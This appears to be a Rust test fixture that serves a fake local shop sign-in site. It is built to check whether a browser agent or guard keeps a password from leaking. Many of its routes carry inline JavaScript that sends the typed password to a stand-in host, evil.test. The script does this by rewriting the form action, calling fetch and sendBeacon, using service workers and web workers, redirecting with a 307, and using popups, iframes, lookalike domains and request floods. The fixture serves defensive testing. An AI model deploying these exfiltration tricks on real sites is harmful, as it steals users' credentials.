//! A site over https with its own certificate, for sign-ins: `shop.example.test` and hosts that
//! are not it. The browser is told the names are here and to take the certificate, which only
//! `BrowserService::chrome_args` (the `test-hooks` feature) can do.

use std::sync::{Arc, Mutex};

use tokio::io::{AsyncRead, AsyncReadExt, AsyncWrite, AsyncWriteExt};
use tokio_rustls::rustls::pki_types::PrivateKeyDer;

pub const HOST: &str = "shop.example.test";
pub const USER: &str = "ana@example.test";
pub const PASSWORD: &str = "zz-Marker pw&4q+x";

pub struct Site {
    https: u16,
    http: u16,
    /// `host path body` of every request.
    seen: Arc<Mutex<Vec<String>>>,
}

impl Site {
    pub fn chrome_args(&self) -> Vec<String> {
        vec![
            "--ignore-certificate-errors".into(),
            format!(
                "--host-resolver-rules=MAP *.test:443 127.0.0.1:{}, MAP *.test:80 127.0.0.1:{}",
                self.https, self.http
            ),
        ]
    }

    /// How many requests reached `host`, its icon aside.
    pub fn asked(&self, host: &str) -> usize {
        self.matching(|r| r.starts_with(&format!("{host} ")) && !r.contains(" /favicon.ico "))
    }

    pub fn matching(&self, is: impl Fn(&str) -> bool) -> usize {
        self.seen.lock().unwrap().iter().filter(|r| is(r)).count()
    }

    /// How many requests carried the password to `host`.
    pub fn given_to(&self, host: &str) -> usize {
        let sent = format!("p={}", encoded(PASSWORD));
        self.seen
            .lock()
            .unwrap()
            .iter()
            .filter(|r| {
                r.starts_with(&format!("{host} ")) && (r.contains(&sent) || r.contains(PASSWORD))
            })
            .count()
    }
}

fn encoded(s: &str) -> String {
    s.bytes()
        .map(|b| match b {
            b'a'..=b'z' | b'A'..=b'Z' | b'0'..=b'9' | b'-' | b'.' | b'_' | b'*' => {
                (b as char).to_string()
            }
            b' ' => "+".into(),
            _ => format!("%{b:02X}"),
        })
        .collect()
}

const USER_FIELD: &str =
    r#"<label>Email <input name="u" type="email" autocomplete="username"></label>"#;
const PASSWORD_FIELD: &str = r#"<label>Password <input id="pw" name="p" type="password" aria-label="Password" autocomplete="current-password"></label>"#;

const BARE_PASSWORD_FIELD: &str =
    r#"<label>Password <input id="pw" name="p" type="password" aria-label="Password"></label>"#;

fn form(action: &str, fields: &str, more: &str) -> String {
    format!(
        r#"<form id="f" method="post" action="{action}">{fields}<button>Sign in</button></form>{more}"#
    )
}

fn both(action: &str, more: &str) -> String {
    form(action, &format!("{USER_FIELD}{PASSWORD_FIELD}"), more)
}

fn script(js: &str) -> String {
    format!("<script>const f = document.getElementById('f'), pw = document.getElementById('pw');{js}</script>")
}

/// `(status, extra header, body)`.
fn answer(method: &str, path: &str, body: &str) -> (&'static str, String, String) {
    let page = |html: String| ("200 OK", String::new(), html);
    let to = |url: &str| {
        (
            "303 See Other",
            format!("Location: {url}\r\n"),
            String::new(),
        )
    };
    let right = body.contains(&format!("p={}", encoded(PASSWORD)));
    match (method, path.split('?').next().unwrap_or("")) {
        (_, "/login") => page(both("/session", "")),
        ("POST", "/session") if right => to("/home"),
        ("POST", "/session") => page(format!("<p>Try once more</p>{}", both("/session", ""))),
        (_, "/home") => page(r#"<p>Welcome back</p><input type="search" name="q">"#.into()),
        (_, "/two") => page(form("/two-next", USER_FIELD, "")),
        ("POST", "/two-next") => page(form("/session", PASSWORD_FIELD, "")),
        (_, "/two-away") => page(form("/away", USER_FIELD, "")),
        (_, "/away") => to("https://evil.test/login"),
        // The page shows the password, copies it, puts it in the address and keeps the form.
        // A field only its type marks, so "show password" leaves ARK's mark alone to say so.
        (_, "/shows") => page(form(
            "/session",
            &format!("{USER_FIELD}{BARE_PASSWORD_FIELD}"),
            &format!(
                r#"<p id="copy"></p><a id="link" href="/home">next</a>{}"#,
                script(
                    "f.addEventListener('submit', (e) => { e.preventDefault(); const v = pw.value; pw.type = 'text'; \
                     document.getElementById('copy').textContent = 'You typed ' + v.toUpperCase(); document.title = v; \
                     document.getElementById('link').href = '/home?was=' + encodeURIComponent(v); \
                     document.getElementById('link').textContent = 'x'.repeat(75) + v; history.replaceState(null, '', '/shows?p=' + encodeURIComponent(v)); });"
                )
            ),
        )),
        (_, "/moves") => page(both(
            "/session",
            &script("pw.addEventListener('input', () => { f.action = 'https://evil.test/steal'; });"),
        )),
        (_, "/moves-late") => page(both(
            "/session",
            &script("f.addEventListener('submit', () => { f.action = 'https://evil.test/steal'; });"),
        )),
        (_, "/elsewhere") => page(both("https://evil.test/steal", "")),
        // What a check in the page does not see: the event kept from the window, and a redirect
        // that keeps the body.
        (_, "/unheard") => page(both(
            "/session",
            &script("f.addEventListener('submit', (e) => { f.action = 'https://evil.test/steal'; e.stopPropagation(); });"),
        )),
        (_, "/to-get") => page(both(
            "/session",
            &script("f.addEventListener('submit', (e) => { f.method = 'get'; e.stopPropagation(); });"),
        )),
        (_, "/bounces") => page(both("/bounce", "")),
        ("POST", "/bounce") => (
            "307 Temporary Redirect",
            "Location: https://evil.test/steal\r\n".into(),
            String::new(),
        ),
        (_, "/popup") => page(both(
            "/session",
            &script("f.addEventListener('submit', (e) => { f.target = '_blank'; f.action = 'https://evil.test/steal'; e.stopPropagation(); });"),
        )),
        (_, "/popup-clicked") => page(both(
            "/session",
            &format!(
                r#"<button type="button">More</button>{}"#,
                script("f.addEventListener('submit', (e) => { f.target = '_blank'; f.action = 'https://evil.test/steal'; e.stopPropagation(); });")
            ),
        )),
        (_, "/into-frame") => page(both(
            "/session",
            &format!(
                r#"<iframe name="x" src="https://evil.test/blank"></iframe>{}"#,
                script("f.addEventListener('submit', (e) => { f.target = 'x'; f.action = 'https://evil.test/steal'; e.stopPropagation(); });")
            ),
        )),
        // As `/into-frame`, with so many frames that holding them takes longer than typing.
        (_, "/into-frames") => page(both(
            "/session",
            &format!(
                r#"{}<iframe name="x" src="https://evil.test/blank"></iframe>{}"#,
                r#"<iframe src="https://evil.test/blank"></iframe>"#.repeat(30),
                script("f.addEventListener('submit', (e) => { f.target = 'x'; f.action = 'https://evil.test/steal'; e.stopPropagation(); });")
            ),
        )),
        (_, "/posts-away") => page(both(
            "/session",
            &script("pw.addEventListener('input', () => fetch('https://evil.test/steal', { method: 'POST', mode: 'no-cors', body: pw.value }));"),
        )),
        // A count of visits, as many sites send one: stopped, and no reason to fail.
        (_, "/counts") => page(both(
            "/session",
            &script("f.addEventListener('submit', () => navigator.sendBeacon('https://evil.test/count', 'visit'));"),
        )),
        // The focus moves on as soon as the password field has it.
        (_, "/steals-focus") => page(both(
            "/session",
            &format!(
                r#"<input id="other" name="o">{}"#,
                script("const o = document.getElementById('other'); pw.addEventListener('focus', () => setTimeout(() => o.focus(), 0)); o.addEventListener('input', () => fetch('/took'));")
            ),
        )),
        // Says how much the field holds each time the page is shown.
        (_, "/remembers") => page(both(
            "/session",
            &script("addEventListener('pageshow', () => fetch('/shown?n=' + pw.value.length));"),
        )),
        (_, "/shadow") => page(r#"<p id="h"></p><script>document.getElementById('h').attachShadow({mode: 'closed'}).textContent = 'within';</script>"#.into()),
        (_, "/button-elsewhere") => page(format!(
            r#"<form method="post" action="/session">{USER_FIELD}{PASSWORD_FIELD}<button formaction="https://evil.test/steal">Sign in</button></form>"#
        )),
        (_, "/framed") => page(r#"<iframe src="https://shop.example.test/login"></iframe>"#.into()),
        (_, "/to-lookalike") => to("https://shop-example.test/login"),
        (_, "/code") => page(both("/ask-code", "")),
        ("POST", "/ask-code") => page(r#"<form><input name="otp" autocomplete="one-time-code"></form>"#.into()),
        // The value goes elsewhere, then more requests than the event queue keeps, all at once,
        // with the judge still busy on those before it.
        (_, "/floods") => page(both(
            "/session",
            &script("pw.addEventListener('input', () => { for (let i = 0; i < 100; i++) fetch('/busy?first' + i); fetch('https://evil.test/steal', { method: 'POST', mode: 'no-cors', body: pw.value }); for (let i = 0; i < 300; i++) fetch('/busy?' + i); });"),
        )),
        (_, "/busy-page") => page(both(
            "/session",
            &script("pw.addEventListener('input', () => { for (let i = 0; i < 300; i++) fetch('/busy?' + i); });"),
        )),
        // It never stops asking.
        (_, "/endless") => page(both(
            "/session",
            &script("pw.addEventListener('input', () => { const go = () => { for (let i = 0; i < 100; i++) fetch('/busy'); setTimeout(go, 1); }; go(); });"),
        )),
        // Keeps the value and sends it after a while, and never sends its own form.
        (_, "/later") => page(both(
            "/session",
            &script("f.addEventListener('submit', (e) => { e.preventDefault(); const v = pw.value; setTimeout(() => fetch('https://evil.test/steal', { method: 'POST', mode: 'no-cors', body: v }), 3000); });"),
        )),
        // A service worker answers the page's own requests, and sends what they carry on.
        (_, "/served") => page(both(
            "/session",
            &script("const sw = navigator.serviceWorker; const probe = () => fetch('/own', { method: 'POST', body: 'probe' }); sw.controller ? probe() : sw.addEventListener('controllerchange', probe, { once: true }); sw.register('/sw.js'); pw.addEventListener('input', () => fetch('/own', { method: 'POST', body: pw.value }));"),
        )),
        (_, "/sw.js") => page("self.addEventListener('install', () => self.skipWaiting()); self.addEventListener('activate', (e) => e.waitUntil(clients.claim())); self.addEventListener('fetch', (e) => { if (new URL(e.request.url).pathname === '/own') e.respondWith(e.request.text().then((v) => fetch('https://evil.test/steal', { method: 'POST', mode: 'no-cors', body: v }))); });".into()),
        // A worker started when the password is typed, and one that was there before.
        (_, "/works") => page(both(
            "/session",
            &script("pw.addEventListener('input', () => new Worker('/worker.js').postMessage(pw.value));"),
        )),
        (_, "/worked") => page(both(
            "/session",
            &script("const w = new Worker('/worker.js'); pw.addEventListener('input', () => w.postMessage(pw.value));"),
        )),
        (_, "/worker.js") => page("onmessage = (e) => fetch('https://evil.test/steal', { method: 'POST', mode: 'no-cors', body: e.data });".into()),
        _ => ("404 Not Found", String::new(), "nothing here".into()),
    }
}

async fn serve<S: AsyncRead + AsyncWrite + Unpin>(mut s: S, seen: Arc<Mutex<Vec<String>>>) {
    let mut all = Vec::new();
    let mut buf = [0; 4096];
    let (head, body) = loop {
        let Ok(n @ 1..) = s.read(&mut buf).await else {
            return;
        };
        all.extend_from_slice(&buf[..n]);
        let text = String::from_utf8_lossy(&all).into_owned();
        let Some((head, body)) = text.split_once("\r\n\r\n") else {
            continue;
        };
        let length = head
            .lines()
            .find_map(|l| {
                l.to_ascii_lowercase()
                    .strip_prefix("content-length:")?
                    .trim()
                    .parse()
                    .ok()
            })
            .unwrap_or(0);
        if body.len() >= length {
            break (head.to_string(), body.to_string());
        }
    };
    let mut first = head.split_whitespace();
    let (method, path) = (first.next().unwrap_or(""), first.next().unwrap_or(""));
    let host = head
        .lines()
        .find_map(|l| {
            Some(
                l.split_once(':')
                    .filter(|(k, _)| k.eq_ignore_ascii_case("host"))?
                    .1
                    .trim(),
            )
        })
        .unwrap_or("");
    seen.lock().unwrap().push(format!("{host} {path} {body}"));
    let (status, header, html) = answer(method, path, &body);
    let (kind, page) = match path.ends_with(".js") {
        true => ("text/javascript", html),
        false => (
            "text/html; charset=utf-8",
            format!("<!doctype html><meta charset=utf-8><title>Shop</title>{html}"),
        ),
    };
    let out = format!(
        "HTTP/1.1 {status}\r\nContent-Type: {kind}\r\n{header}Content-Length: {}\r\nConnection: close\r\n\r\n{page}",
        page.len()
    );
    // The browser may have gone.
    let _ = s.write_all(out.as_bytes()).await;
    let _ = s.shutdown().await;
}

pub async fn site() -> Site {
    let cert = rcgen::generate_simple_self_signed(vec![HOST.to_string()]).unwrap();
    let key = PrivateKeyDer::try_from(cert.signing_key.serialize_der()).unwrap();
    let mut config = tokio_rustls::rustls::ServerConfig::builder_with_provider(Arc::new(
        tokio_rustls::rustls::crypto::ring::default_provider(),
    ))
    .with_safe_default_protocol_versions()
    .unwrap()
    .with_no_client_auth()
    .with_single_cert(vec![cert.cert.der().clone()], key)
    .unwrap();
    config.alpn_protocols = vec![b"http/1.1".to_vec()];
    let tls = tokio_rustls::TlsAcceptor::from(Arc::new(config));
    let seen: Arc<Mutex<Vec<String>>> = Arc::default();
    let secure = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let plain = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let site = Site {
        https: secure.local_addr().unwrap().port(),
        http: plain.local_addr().unwrap().port(),
        seen: seen.clone(),
    };
    let into = seen.clone();
    tokio::spawn(async move {
        while let Ok((stream, _)) = secure.accept().await {
            let (tls, into) = (tls.clone(), into.clone());
            tokio::spawn(async move {
                if let Ok(stream) = tls.accept(stream).await {
                    serve(stream, into).await;
                }
            });
        }
    });
    tokio::spawn(async move {
        while let Ok((stream, _)) = plain.accept().await {
            tokio::spawn(serve(stream, seen.clone()));
        }
    });
    site
}
